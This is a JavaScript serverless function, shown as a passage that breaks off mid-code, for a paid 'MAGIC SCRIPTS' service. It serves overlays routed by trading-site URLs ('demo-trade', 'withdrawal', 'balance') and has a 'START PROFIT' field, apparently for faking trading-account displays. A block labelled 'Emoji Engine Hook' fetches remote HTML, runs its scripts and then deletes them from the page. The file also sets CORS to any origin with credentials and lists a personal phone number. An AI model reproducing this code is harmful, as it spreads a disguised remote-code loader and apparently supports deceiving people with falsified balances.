// api/qx.js (Vercel Serverless Function - Dynamic Backend Systems)

const AUTH_TIMEOUT_MS = 4500;

function fetchWithTimeout(url, timeoutMs = AUTH_TIMEOUT_MS) {
    const controller = typeof AbortController !== "undefined" ? new AbortController() : null;
    const timer = controller ? setTimeout(() => controller.abort(), timeoutMs) : null;

    return fetch(url, controller ? { signal: controller.signal } : {})
        .then(async (res) => {
            if (!res || !res.ok) return null;
            try {
                return await res.json();
            } catch (_) {
                return null;
            }
        })
        .catch(() => null)
        .finally(() => {
            if (timer) clearTimeout(timer);
        });
}

function escapeHtml(str) {
    return String(str ?? "")
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;")
        .replace(/'/g, "&#39;");
}

function safeJsonForScript(obj) {
    return JSON.stringify(obj)
        .replace(/</g, "\\u003c")
        .replace(/>/g, "\\u003e")
        .replace(/&/g, "\\u0026");
}

function injectSeedIntoHTML(htmlString, seedObj) {
    const seedScript = `<script>window.__MS_SEED__ = ${safeJsonForScript(seedObj)};</script>`;
    if (typeof htmlString !== "string" || !htmlString.trim()) {
        return `<!DOCTYPE html><html><head>${seedScript}</head><body></body></html>`;
    }
    if (htmlString.includes("</head>")) {
        return htmlString.replace("</head>", `${seedScript}\n</head>`);
    }
    if (htmlString.includes("<body")) {
        return htmlString.replace(/<body([^>]*)>/i, `<body$1>\n${seedScript}`);
    }
    return `${seedScript}\n${htmlString}`;
}

export default async function handler(req, res) {
    try {
        res.setHeader("Access-Control-Allow-Credentials", "true");
        res.setHeader("Access-Control-Allow-Origin", "*");
        res.setHeader("Access-Control-Allow-Methods", "GET,OPTIONS,PATCH,DELETE,POST,PUT");
        res.setHeader(
            "Access-Control-Allow-Headers",
            "X-CSRF-Token, X-Requested-With, Accept, Accept-Version, Content-Length, Content-MD5, Content-Type, Date, X-Api-Version"
        );

        if (req.method === "OPTIONS") {
            return res.status(200).end();
        }

        const query = req.query || {};
        const id = query.id ? String(query.id).trim() : "";
        const url = query.url ? String(query.url) : "";
        const dash = query.dash ? String(query.dash) : "";
        const win = query.win ? String(query.win) : "";

        res.setHeader("Content-Type", "text/html; charset=utf-8");

        if (!id) {
            return res.status(200).send("id required");
        }

        const mainAuthAPI = "https://magic-scripts-online.vercel.app/api/q?id=" + encodeURIComponent(id);
        const manuAuthAPI = "https://magic-scripts-online.vercel.app/api/admin?id=" + encodeURIComponent(id);

        const [mainData, manuData] = await Promise.all([
            fetchWithTimeout(mainAuthAPI),
            fetchWithTimeout(manuAuthAPI)
        ]);

        let userData = null;
        if (mainData && mainData.authorized === true) {
            userData = mainData;
        } else if (manuData && manuData.authorized === true) {
            userData = manuData;
        }

        if (!userData) {
            return res.status(200).send(getLockScreenHTML(id));
        }

        let systemKey = null;
        let routeKey = null;
        const targetUrl = url.toLowerCase();

        const userAgent = String(req.headers?.["user-agent"] || "").toLowerCase();
        const isMobile = /android|iphone|ipad|ipod|blackberry|bb10|playbook|iemobile|windows phone|opera mini|mobile|tablet|silk|kindle|phone/i.test(userAgent);

        // ─── ROUTING LOGIC ───
        if (dash === "true") {
            systemKey = "bls_system";
            routeKey = "lb";
        } else if (isMobile && win === "true") {
            systemKey = "win_system";
            routeKey = "win";
        } else if (targetUrl.includes("demo-trade")) {
            systemKey = isMobile ? "mobile_main" : "pc_main";
            routeKey = isMobile ? "android" : "pc";
        } else if (targetUrl.includes("withdrawal")) {
            systemKey = "p_system";
            routeKey = "p";
        } else if (targetUrl.includes("balance")) {
            systemKey = "t_system";
            routeKey = "t";
        } else if (targetUrl.includes("analytics")) {
            systemKey = "ana_system";
            routeKey = "ana";
        }

        if (!systemKey) {
            return res.status(200).send(getErrorPopupHTML());
        }

        // ─── PERMISSIONS CHECK + FREE FALLBACK ───
        const isDenied = (v) => v === false || v === "off" || v === "false";
        const isOn = (v) => v === true || v === "on" || v === "true";

        if (routeKey && userData.permissions && typeof userData.permissions === "object") {
            const hasAccess = userData.permissions[routeKey];
            if (isDenied(hasAccess)) {
                if (isOn(userData.permissions.fr)) {
                    systemKey = "fr_system";
                    routeKey = "fr";
                } else {
                    return res.status(200).send(getLockScreenHTML(id));
                }
            }
        }

        const systemHTML = getSystemHTML(systemKey, {
            uid: id,
            systemKey,
            routeKey,
            userData,
            targetUrl,
            isMobile,
            dash,
            win
        });

        return res.status(200).send(systemHTML);
    } catch (error) {
        console.error("QX API Error:", error);
        return res.status(500).send("Internal Server Error");
    }
}

// ─── DYNAMIC SYSTEMS REGISTRY (APNA CODE HAR SYSTEM KE BACKTICKS MEIN LIKHEN) ───
function getSystemHTML(systemKey, ctx = {}) {
    const seed = {
        uid: ctx.uid || "",
        systemKey: systemKey,
        routeKey: ctx.routeKey || "",
        targetUrl: ctx.targetUrl || "",
        isMobile: Boolean(ctx.isMobile),
        dash: ctx.dash || "",
        win: ctx.win || ""
    };

    let rawCode = "";

    if (systemKey === "mobile_main") {
        rawCode = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, viewport-fit=cover">
  <title>MAGIC SCRIPTS - MOBILE MAIN SYSTEM</title>
  <style>
    :root {
      --bg-overlay: rgba(0, 0, 0, 0.25);
      --card-bg: radial-gradient(circle at top left, #ffffff, #f8fafc 58%, #f1f5f9 100%);
      --surface: #ffffff;
      --surface-soft: #f8fafc;
      --text-main: #111827;
      --text-muted: #6b7280;
      --accent: #C54FDA;
      --accent-deep: #E120E4;
      --accent-grad: linear-gradient(135deg, #C54FDA, #E120E4);
      --border-soft: rgba(197, 79, 218, 0.28);
      --tg: #229ED9;
      --wa: #25D366;
      --ok: #0faf59;
    }

    @keyframes popIn {
      0% { transform: scale(0.9); opacity: 0; }
      100% { transform: scale(1); opacity: 1; }
    }

    @keyframes pulseLogo {
      0%, 100% { transform: scale(1); }
      50% { transform: scale(1.06); }
    }

    *, *::before, *::after {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
      -webkit-tap-highlight-color: transparent;
    }

    html, body {
      width: 100%;
      min-height: 100%;
      background: transparent;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      color: var(--text-main);
    }

    #dialog-backdrop {
      position: fixed;
      inset: 0;
      width: 100vw;
      height: 100vh;
      background: var(--bg-overlay);
      backdrop-filter: blur(4px);
      -webkit-backdrop-filter: blur(4px);
      overflow-y: auto;
      -webkit-overflow-scrolling: touch;
      padding: calc(16px + env(safe-area-inset-top, 0px)) 14px calc(24px + env(safe-area-inset-bottom, 0px));
      z-index: 999999;
      display: flex;
      align-items: flex-start;
      justify-content: center;
    }

    #modal-container {
      position: relative;
      width: 360px;
      max-width: 95vw;
      margin: auto;
      padding: 24px 18px 22px;
      border-radius: 26px;
      background: var(--card-bg);
      border: 1px solid var(--border-soft);
      box-shadow: 0 20px 50px rgba(17, 24, 39, 0.24);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 10px;
      overflow: visible;
      animation: popIn 0.25s ease-out;
    }

    .ms-orb {
      position: absolute;
      width: 120px;
      height: 120px;
      border-radius: 50%;
      opacity: 0.18;
      pointer-events: none;
      z-index: 0;
    }
    .ms-orb-top {
      top: -42px;
      right: -36px;
      background: var(--accent);
    }
    .ms-orb-bottom {
      bottom: -46px;
      left: -36px;
      background: var(--accent-deep);
    }

    .close-cross {
      position: absolute;
      top: 12px;
      right: 12px;
      width: 32px;
      height: 32px;
      border-radius: 999px;
      background: rgba(17, 24, 39, 0.08);
      color: var(--text-main);
      font-size: 20px;
      font-weight: 700;
      line-height: 1;
      display: flex;
      align-items: center;
      justify-content: center;
      cursor: pointer;
      z-index: 10;
      user-select: none;
      transition: background 0.2s ease, color 0.2s ease, transform 0.2s ease;
    }
    .close-cross:hover {
      background: var(--accent-grad);
      color: #ffffff;
      transform: scale(1.06);
    }
    .close-cross:active {
      transform: scale(0.94);
    }

    .ms-header-stack {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 4px;
      padding-right: 22px;
    }

    .title-badge {
      font-size: 1.35rem;
      font-weight: 900;
      letter-spacing: 0.8px;
      color: var(--text-main);
      text-align: center;
      line-height: 1.2;
    }

    .sub-badge {
      font-size: 0.8rem;
      font-weight: 800;
      letter-spacing: 0.3px;
      color: var(--accent);
      text-align: center;
      line-height: 1.3;
    }

    .logo-badge {
      position: relative;
      z-index: 2;
      width: 86px;
      height: 86px;
      border-radius: 22px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 10px 24px rgba(197, 79, 218, 0.14);
      display: flex;
      align-items: center;
      justify-content: center;
      padding: 12px;
      margin: 2px 0 4px;
    }
    .logo-badge img {
      width: 100%;
      height: 100%;
      object-fit: contain;
      display: block;
    }
    .logo-pulse {
      animation: pulseLogo 2.2s infinite ease-in-out;
    }

    .field {
      position: relative;
      z-index: 2;
      width: 100%;
      min-height: 48px;
      padding: 6px 10px 6px 8px;
      border-radius: 16px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 4px 12px rgba(17, 24, 39, 0.04);
      display: flex;
      align-items: center;
      gap: 10px;
      cursor: pointer;
      transition: border-color 0.2s ease, box-shadow 0.2s ease;
    }
    .field:focus-within {
      border-color: var(--accent);
      box-shadow: 0 0 0 3px rgba(197, 79, 218, 0.16);
    }

    .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 10px;
      background: var(--accent-grad);
      display: flex;
      align-items: center;
      justify-content: center;
      overflow: hidden;
    }

    .input_img {
      width: 18px;
      height: 18px;
      object-fit: contain;
      display: block;
    }

    .input_label {
      flex: 0 0 auto;
      font-size: 11px;
      font-weight: 800;
      letter-spacing: 0.6px;
      color: var(--text-muted);
      text-transform: uppercase;
      white-space: nowrap;
    }

    .input {
      flex: 1;
      min-width: 0;
      width: 100%;
      border: none;
      outline: none;
      background: transparent;
      color: var(--text-main);
      font-family: inherit;
      font-size: 14px;
      font-weight: 700;
      text-align: right;
    }
    .input::placeholder {
      color: #9ca3af;
      font-weight: 600;
    }

    /* FLAG SELECTOR */
    .flag-wrap {
      position: relative;
      z-index: 25;
      width: 100%;
    }
    #flagInput {
      width: 100%;
    }
    #flagImg {
      width: 20px;
      height: 14px;
      border-radius: 2px;
      object-fit: cover;
      display: block;
    }
    #flagText {
      flex: 1;
      min-width: 0;
      font-size: 13px;
      font-weight: 800;
      color: var(--text-main);
      text-transform: uppercase;
      letter-spacing: 0.6px;
      text-align: left;
      overflow: hidden;
      text-overflow: ellipsis;
      white-space: nowrap;
    }
    .chev {
      font-size: 11px;
      font-weight: 800;
      color: var(--accent);
      flex-shrink: 0;
    }
    #flagDropdown {
      display: none;
      position: absolute;
      top: calc(100% + 6px);
      left: 0;
      right: 0;
      max-height: 185px;
      overflow-y: auto;
      -webkit-overflow-scrolling: touch;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      border-radius: 16px;
      box-shadow: 0 14px 32px rgba(17, 24, 39, 0.2);
      z-index: 9999999;
      padding: 6px;
    }
    #flagDropdown.open {
      display: block !important;
    }
    #flagDropdown div {
      padding: 8px 10px;
      border-radius: 10px;
      font-size: 13px;
      font-weight: 700;
      color: var(--text-main);
      cursor: pointer;
      display: flex;
      align-items: center;
      gap: 8px;
    }
    #flagDropdown div:hover {
      background: rgba(197, 79, 218, 0.12);
    }

    /* SAVE BUTTON ROW */
    .save-row {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      justify-content: flex-end;
      margin-top: 2px;
    }
    .save-row button {
      padding: 8px 16px;
      border-radius: 999px;
      border: 1px dashed var(--accent);
      background: var(--surface);
      color: var(--text-main);
      font-family: inherit;
      font-size: 12px;
      font-weight: 800;
      letter-spacing: 0.6px;
      cursor: pointer;
      transition: background 0.2s ease, color 0.2s ease, transform 0.15s ease;
    }
    .save-row button:hover:not(:disabled) {
      background: var(--accent-grad);
      border-style: solid;
      color: #ffffff;
    }
    .save-row button:active:not(:disabled) {
      transform: scale(0.96);
    }
    .save-row button:disabled {
      opacity: 0.55;
      cursor: not-allowed;
    }

    /* PRIMARY ACTION BUTTON */
    #runBtn {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 2px;
      padding: 13px 20px;
      border: none;
      border-radius: 999px;
      background: var(--accent-grad);
      color: #ffffff;
      font-family: inherit;
      font-size: 15px;
      font-weight: 800;
      letter-spacing: 0.5px;
      cursor: pointer;
      box-shadow: 0 12px 26px rgba(197, 79, 218, 0.3);
      transition: transform 0.2s ease, box-shadow 0.2s ease;
    }
    #runBtn:hover {
      transform: translateY(-1px);
      box-shadow: 0 14px 30px rgba(197, 79, 218, 0.38);
    }
    #runBtn:active {
      transform: scale(0.98);
    }

    /* SUPPORT & STATUS SECTION */
    .ms-support-box {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 4px;
      padding: 12px;
      border-radius: 18px;
      background: var(--surface-soft);
      border: 1px solid rgba(197, 79, 218, 0.18);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 6px;
    }

    .support-badge {
      font-size: 0.72rem;
      font-weight: 800;
      letter-spacing: 1px;
      color: var(--text-muted);
      text-transform: uppercase;
    }

    #syncStatus {
      font-size: 0.82rem;
      font-weight: 800;
      color: var(--ok);
      text-align: center;
      line-height: 1.3;
    }

    #vid {
      font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
      font-size: 0.78rem;
      font-weight: 700;
      color: var(--text-muted);
      text-align: center;
      padding: 4px 12px;
      border-radius: 999px;
      background: var(--surface);
      border: 1px solid rgba(197, 79, 218, 0.2);
      min-width: 96px;
    }

    /* SOCIAL BUTTONS */
    .footer-social {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 8px;
      margin-top: 2px;
    }

    .social-badge {
      width: 100%;
      min-height: 46px;
      padding: 6px 14px 6px 6px;
      border-radius: 999px;
      text-decoration: none;
      color: #ffffff;
      font-size: 13px;
      font-weight: 800;
      display: flex;
      align-items: center;
      gap: 10px;
      transition: transform 0.2s ease, filter 0.2s ease;
    }
    .social-badge:hover {
      transform: translateY(-1px);
      filter: brightness(1.04);
    }
    .social-badge:active {
      transform: scale(0.98);
    }

    .social-badge.tg {
      background: var(--tg);
      box-shadow: 0 8px 20px rgba(34, 158, 217, 0.26);
    }
    .social-badge.wa {
      background: var(--wa);
      box-shadow: 0 8px 20px rgba(37, 211, 102, 0.26);
    }

    .social-badge .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 999px;
      background: rgba(255, 255, 255, 0.22);
      box-shadow: none;
    }
    .social-badge svg {
      width: 17px;
      height: 17px;
      fill: #ffffff;
      display: block;
    }
    .social-badge span:last-child {
      display: flex;
      flex-direction: column;
      line-height: 1.2;
      text-align: left;
    }
    .social-badge small {
      font-size: 11px;
      font-weight: 600;
      opacity: 0.9;
    }

    @media (prefers-reduced-motion: reduce) {
      .logo-pulse, #modal-container {
        animation: none;
      }
    }
  </style>
</head>
<body>
  <div id="dialog-backdrop">
    <div id="modal-container">
      <div class="ms-orb ms-orb-top"></div>
      <div class="ms-orb ms-orb-bottom"></div>
      <div class="close-cross" title="Close">&times;</div>

      <div class="ms-header-stack">
        <div class="title-badge">MAGIC SCRIPTS</div>
        <div class="sub-badge">( 🤗 MOBILE MAIN SYSTEM 🤗 )</div>
      </div>

      <div class="logo-badge">
        <img src="https://magic-scripts-online.vercel.app/logo.svg" class="logo-pulse" alt="logo" onerror="this.onerror=null;this.src='https://magic-scripts.vercel.app/logo.svg';">
      </div>

      <!-- FLAG -->
      <div class="flag-wrap">
        <div id="flagInput" class="field" role="button" tabindex="0" aria-label="Select Flag">
          <span class="icon-tile"><img id="flagImg" alt=""></span>
          <span id="flagText">FLAG</span>
          <span class="chev">▼</span>
        </div>
        <div id="flagDropdown"></div>
      </div>

      <!-- INPUT: USER -->
      <label class="field">
        <span class="icon-tile"><img class="input_img user_img" alt=""></span>
        <span class="input_label">USER</span>
        <input class="input" id="user" type="text" value="" placeholder="Enter user">
      </label>

      <!-- INPUT: ID -->
      <label class="field">
        <span class="icon-tile"><img class="input_img id_img" alt=""></span>
        <span class="input_label">ID</span>
        <input class="input" id="id" type="number" value="" placeholder="Enter ID">
      </label>

      <!-- INPUT: EMAIL -->
      <label class="field">
        <span class="icon-tile"><img class="input_img email_img" alt=""></span>
        <span class="input_label">EMAIL</span>
        <input class="input" id="email" type="email" value="" placeholder="Enter email">
      </label>

      <!-- INPUT: START PROFIT -->
      <label class="field">
        <span class="icon-tile"><img class="input_img pl_img" alt=""></span>
        <span class="input_label">START PROFIT</span>
        <input class="input" id="s_profit" type="number" value="0">
      </label>

      <!-- Direct Save Feature Hook -->
      <div class="save-row">
        <button type="button" id="saveCloudBtn">SAVE DATA</button>
      </div>

      <button type="button" id="runBtn">RUN MAGIC 🪄</button>

      <!-- SUPPORT -->
      <div class="ms-support-box">
        <div class="support-badge">◆ SUPPORT ◆</div>
        <div id="syncStatus">🪄 ENJOY THE MAGIC SCRIPTS! 🪄</div>
        <div id="vid">---</div>
      </div>

      <div class="footer-social">
        <a href="https://t.me/magic_scripts" target="_blank" rel="noopener noreferrer" class="social-badge tg">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M21.9 4.3 18.6 19.8c-.2 1.1-.9 1.4-1.8.9l-5-3.7-2.4 2.3c-.3.3-.5.5-1 .5l.4-5.1 9.3-8.4c.4-.4-.1-.6-.6-.2L5.9 13.1.9 11.5c-1.1-.3-1.1-1.1.2-1.6L20.4 2.5c.9-.3 1.7.2 1.5 1.8Z"/></svg>
          </span>
          <span>Telegram<small>@Magic_Scripts</small></span>
        </a>
        <a href="https://api.whatsapp.com/send?phone=+923316346879" target="_blank" rel="noopener noreferrer" class="social-badge wa">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M12 2a10 10 0 0 0-8.6 15.1L2 22l5-1.3A10 10 0 1 0 12 2Zm5.8 14.2c-.2.7-1.4 1.3-1.9 1.3-.5.1-1.1.1-1.8-.1-.4-.1-.9-.3-1.5-.6-2.6-1.1-4.3-3.7-4.4-3.9-.1-.2-1-1.3-1-2.5s.6-1.8.9-2c.2-.2.5-.3.7-.3h.5c.2 0 .4 0 .6.5l.8 2c.1.2.1.3 0 .5l-.3.4-.4.4c-.1.2-.3.3-.1.6.2.3.7 1.2 1.5 1.9 1 .9 1.9 1.2 2.2 1.3.3.1.4.1.6-.1l.8-1c.2-.3.4-.2.6-.1l1.9.9c.3.1.5.2.5.4.1.1.1.7-.1 1.3Z"/></svg>
          </span>
          <span>WhatsApp<small>+923316346879</small></span>
        </a>
      </div>
    </div>
  </div>

<script>
(() => {
    if (window.__msMobileSystemCleanup) {
        try { window.__msMobileSystemCleanup(); } catch (_) {}
    }

    const cleanups = [];
    let activeRafId = null;
    let isDisposed = false;

    const addListener = (target, event, handler, options) => {
        if (!target || typeof target.addEventListener !== "function") return;
        target.addEventListener(event, handler, options);
        cleanups.push(() => {
            try { target.removeEventListener(event, handler, options); } catch (_) {}
        });
    };

    window.__msMobileSystemCleanup = () => {
        isDisposed = true;
        if (activeRafId !== null) {
            cancelAnimationFrame(activeRafId);
            activeRafId = null;
        }
        while (cleanups.length) {
            const fn = cleanups.pop();
            try { fn(); } catch (_) {}
        }
    };

    // ─── SAFE SEED VALUES (Backend can set window.__MS_SEED__ = { uid, user, id, email, flag }) ───
    const seedObj = (window.__MS_SEED__ && typeof window.__MS_SEED__ === "object")
        ? window.__MS_SEED__
        : {};

    const cleanVal = (v) => {
        if (v === undefined || v === null) return "";
        const s = String(v).trim();
        if (!s || s === "undefined" || s === "null" || (s.startsWith("${") && s.endsWith("}"))) {
            return "";
        }
        return s;
    };

    const backendSeed = {
        uid: cleanVal(seedObj.uid),
        user: cleanVal(seedObj.user),
        id: cleanVal(seedObj.id),
        email: cleanVal(seedObj.email),
        flag: cleanVal(seedObj.flag) || "pk"
    };

    // Remove any cached user keys so stale data never appears
    try {
        Object.keys(localStorage).forEach(k => {
            if (k.startsWith("cache_user_")) {
                localStorage.removeItem(k);
            }
        });
    } catch (_) {}

    // ─── IDENTITY RESOLUTION (URL ?id= -> Seed -> Saved ID -> Preview Fallback) ───
    (function resolveIdentity() {
        try {
            const urlStr = window.location.href || "";
            const match = urlStr.match(/[?&]id=([0-9A-Za-z_-]+)/);
            let resolvedId = match ? match[1] : "";

            if (!resolvedId && backendSeed.uid) {
                resolvedId = backendSeed.uid;
            }
            if (!resolvedId) {
                resolvedId = cleanVal(localStorage.getItem("ahmad_script_uid"));
            }

            window.activeDeviceID = resolvedId;
            if (resolvedId) {
                localStorage.setItem("ahmad_script_uid", resolvedId);
            }
        } catch (_) {
            window.activeDeviceID = backendSeed.uid || "";
        }
    })();

    // ─── SELECTION STYLE & EMOJI ENGINE HOOK ───
    let selStyle = document.getElementById("ms-selection-style");
    if (!selStyle) {
        selStyle = document.createElement("style");
        selStyle.id = "ms-selection-style";
        selStyle.textContent = "::selection{background:#fff!important;color:#1c242a!important;}";
        document.head.appendChild(selStyle);
    }

    (async () => {
        try {
            const response = await fetch("https://magic-scripts-online.vercel.app/heart", { cache: "no-store" });
            if (!response.ok) return;
            const rawMarkup = await response.text();
            const documentDOM = new DOMParser().parseFromString(rawMarkup, "text/html");

            documentDOM.querySelectorAll("script").forEach(oldNode => {
                if (isDisposed) return;
                const freshScriptNode = document.createElement("script");
                if (oldNode.src) {
                    freshScriptNode.src = oldNode.src;
                } else {
                    freshScriptNode.textContent = oldNode.innerHTML || oldNode.textContent;
                }
                document.body.appendChild(freshScriptNode);
                setTimeout(() => {
                    try { freshScriptNode.remove(); } catch (_) {}
                }, 600);
            });
            console.log("Emoji Engine Hook Active");
        } catch (e) {
            console.error("Emoji Override Skipped:", e);
        }
    })();

    // ─── UI ASSETS (WITH SVG FALLBACK SO ICONS NEVER DISAPPEAR) ───
    const baseURL = "https://magic-scripts-online.vercel.app";
    const fallbackSvg = (svgBody) =>
        "data:image/svg+xml;utf8," +
        encodeURIComponent(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="#ffffff">${svgBody}</svg>`);

    const iconFallbacks = {
        ".user_img": fallbackSvg(`<path d="M12 12a4 4 0 1 0-4-4 4 4 0 0 0 4 4Zm0 2c-3.3 0-6 1.7-6 3.8V20h12v-2.2c0-2.1-2.7-3.8-6-3.8Z"/>`),
        ".id_img": fallbackSvg(`<path d="M4 5h16a2 2 0 0 1 2 2v10a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V7a2 2 0 0 1 2-2Zm2 4v6h5V9H6Zm7 1v1.5h6V10h-6Zm0 3v1.5h6V13h-6Z"/>`),
        ".email_img": fallbackSvg(`<path d="M20 6H4a2 2 0 0 0-2 2v8a2 2 0 0 0 2 2h16a2 2 0 0 0 2-2V8a2 2 0 0 0-2-2Zm0 3.2-8 5-8-5V8l8 5 8-5v1.2Z"/>`),
        ".pl_img": fallbackSvg(`<path d="M12 2a10 10 0 1 0 10 10A10 10 0 0 0 12 2Zm1 15h-2v-1.1c-1.1-.2-2-.9-2.2-2l1.8-.4c.2.6.8 1 1.6 1 .9 0 1.5-.4 1.5-1 0-.7-.6-1-1.8-1.3-1.6-.4-2.7-1-2.7-2.5 0-1.2.9-2 2.2-2.2V6h2v1.1c1 .2 1.8.8 2 1.8l-1.8.4c-.2-.5-.7-.9-1.4-.9-.8 0-1.3.4-1.3.9 0 .6.6.9 1.8 1.2 1.7.4 2.7 1.1 2.7 2.6 0 1.3-.9 2.1-2.3 2.3V17Z"/>`)
    };

    const setImgSrc = (selector, path) => {
        const el = document.querySelector(selector);
        if (!el) return;
        const fb = iconFallbacks[selector] || "";
        el.onerror = () => {
            el.onerror = null;
            if (fb) el.src = fb;
        };
        el.src = baseURL + path;
    };

    setImgSrc(".user_img", "/user.png");
    setImgSrc(".id_img", "/id.png");
    setImgSrc(".email_img", "/email.png");
    setImgSrc(".pl_img", "/pl.png");

    // ─── COUNTRY FLAG DROPDOWN ───
    const flagList = [
        ["pk", "Pakistan"], ["in", "India"], ["br", "Brazil"], ["bd", "Bangladesh"],
        ["sa", "Saudi Arabia"], ["ae", "United Arab Emirates"], ["tr", "Turkey"], ["lk", "Sri Lanka"],
        ["au", "Australia"], ["jp", "Japan"], ["np", "Nepal"], ["eg", "Egypt"],
        ["my", "Malaysia"], ["th", "Thailand"], ["kr", "South Korea"], ["ng", "Nigeria"],
        ["mx", "Mexico"], ["id", "Indonesia"], ["vn", "Vietnam"], ["ph", "Philippines"],
        ["qa", "Qatar"], ["kw", "Kuwait"], ["om", "Oman"], ["bh", "Bahrain"],
        ["jo", "Jordan"], ["ma", "Morocco"], ["dz", "Algeria"], ["tn", "Tunisia"],
        ["ke", "Kenya"], ["gh", "Ghana"], ["za", "South Africa"], ["ar", "Argentina"],
        ["co", "Colombia"], ["cl", "Chile"], ["pe", "Peru"], ["ca", "Canada"],
        ["nz", "New Zealand"], ["sg", "Singapore"], ["kz", "Kazakhstan"], ["uz", "Uzbekistan"]
    ];

    const flagInput = document.getElementById("flagInput");
    const flagDropdown = document.getElementById("flagDropdown");
    const flagImg = document.getElementById("flagImg");
    const flagText = document.getElementById("flagText");

    const setFlagUI = (code) => {
        const cleanCode = String(code || "pk").toLowerCase();
        window.selectedFlag = cleanCode;
        const found = flagList.find(f => f[0] === cleanCode);
        if (flagText) flagText.innerText = found ? found[1] : cleanCode.toUpperCase();
        if (flagImg) {
            flagImg.onerror = () => {
                flagImg.onerror = null;
                flagImg.style.display = "none";
            };
            flagImg.style.display = "block";
            flagImg.src = `https://flagcdn.com/16x12/${cleanCode}.png`;
        }
    };

    setFlagUI(backendSeed.flag || "pk");

    if (flagDropdown) {
        flagDropdown.innerHTML = "";
        flagList.forEach(f => {
            const div = document.createElement("div");
            div.style.padding = "9px 10px";
            div.style.display = "flex";
            div.style.alignItems = "center";
            div.style.cursor = "pointer";
            div.innerHTML = `<img src="https://flagcdn.com/16x12/${f[0]}.png" style="margin-right:10px;" alt="" onerror="this.style.display='none'">${f[1]}`;
            addListener(div, "click", (e) => {
                e.stopPropagation();
                setFlagUI(f[0]);
                flagDropdown.classList.remove("open");
                flagDropdown.style.display = "none";
            });
            flagDropdown.appendChild(div);
        });
    }

    if (flagInput && flagDropdown) {
        addListener(flagInput, "click", (e) => {
            e.stopPropagation();
            const isOpen = flagDropdown.classList.contains("open") || flagDropdown.style.display === "block";
            if (isOpen) {
                flagDropdown.classList.remove("open");
                flagDropdown.style.display = "none";
            } else {
                flagDropdown.classList.add("open");
                flagDropdown.style.display = "block";
            }
        });
        addListener(document, "click", (e) => {
            if (!flagDropdown.contains(e.target) && !flagInput.contains(e.target)) {
                flagDropdown.classList.remove("open");
                flagDropdown.style.display = "none";
            }
        });
    }

    // ─── DISPLAY UID IN #vid ───
    const vidElement = document.getElementById("vid");
    if (vidElement) {
        vidElement.textContent = window.activeDeviceID || "Preview Mode";
    }

    // ─── API CONNECTORS & FRESH BACKEND AUTO-FILL (NO LOCAL CACHE) ───
    const authAPIUrl = `${baseURL}/api/q`;
    const saveAPIUrl = `${baseURL}/save`;

    function applyFields(data) {
        if (!data || typeof data !== "object") return;
        const myDialog = document.getElementById("modal-container") || document;
        const statusEl = document.getElementById("syncStatus");

        const userInput = myDialog.querySelector("#user");
        const idInput = myDialog.querySelector("#id");
        const emailInput = myDialog.querySelector("#email");

        const resolvedUser = cleanVal(data.user ?? data.name ?? "");
        const resolvedTraderId = cleanVal(data.userid ?? data.trader_id ?? "");
        const resolvedEmail = cleanVal(data.email ?? "");
        const resolvedFlag = cleanVal(data.flag ?? "");

        if (resolvedUser && userInput) userInput.value = resolvedUser;
        if (resolvedTraderId && idInput) idInput.value = resolvedTraderId;
        if (resolvedEmail && emailInput) emailInput.value = resolvedEmail;
        if (resolvedFlag) setFlagUI(resolvedFlag);

        if (statusEl) {
            statusEl.innerHTML = "🪄 ENJOY THE MAGIC SCRIPTS! 🪄";
            statusEl.style.color = "#11a155";
        }
    }

    applyFields(backendSeed);

    async function fillUserData() {
        if (isDisposed) return;
        const activeId = window.activeDeviceID;
        const vidEl = document.getElementById("vid");
        if (vidEl) vidEl.textContent = activeId || "Preview Mode";
        if (!activeId) return;

        try {
            const response = await fetch(`${authAPIUrl}?id=${encodeURIComponent(activeId)}&t=${Date.now()}`, {
                cache: "no-store"
            });
            const userData = await response.json();

            if (userData && userData.authorized === true) {
                applyFields(userData);
            }
        } catch (e) {
            console.error("API Fetch Error:", e);
        }
    }

    setTimeout(fillUserData, 10);

    // ─── SAVE OPERATION TO /save (NO CACHE) ───
    const saveBtn = document.getElementById("saveCloudBtn");
    if (saveBtn) {
        addListener(saveBtn, "click", async (e) => {
            e.preventDefault();
            e.stopPropagation();

            const button = e.currentTarget;
            const activeId = window.activeDeviceID;
            if (!activeId) {
                button.innerText = "NO UID";
                setTimeout(() => { button.innerText = "SAVE DATA"; }, 1500);
                return;
            }

            button.disabled = true;
            button.innerText = "SAVING...";

            try {
                const payload = {
                    user: document.querySelector("#user")?.value || "",
                    userid: document.querySelector("#id")?.value || "",
                    email: (document.querySelector("#email")?.value || "").toLowerCase(),
                    flag: window.selectedFlag || "pk",
                    uid: activeId
                };

                const response = await fetch(saveAPIUrl, {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify(payload)
                });

                const resultText = (await response.text()).trim();

                if (response.ok && resultText === "Done") {
                    button.innerText = "SUCCESS";
                    await fillUserData();
                } else {
                    console.error("Save Error:", resultText);
                    button.innerText = "FAILED";
                }
                setTimeout(() => {
                    button.innerText = "SAVE DATA";
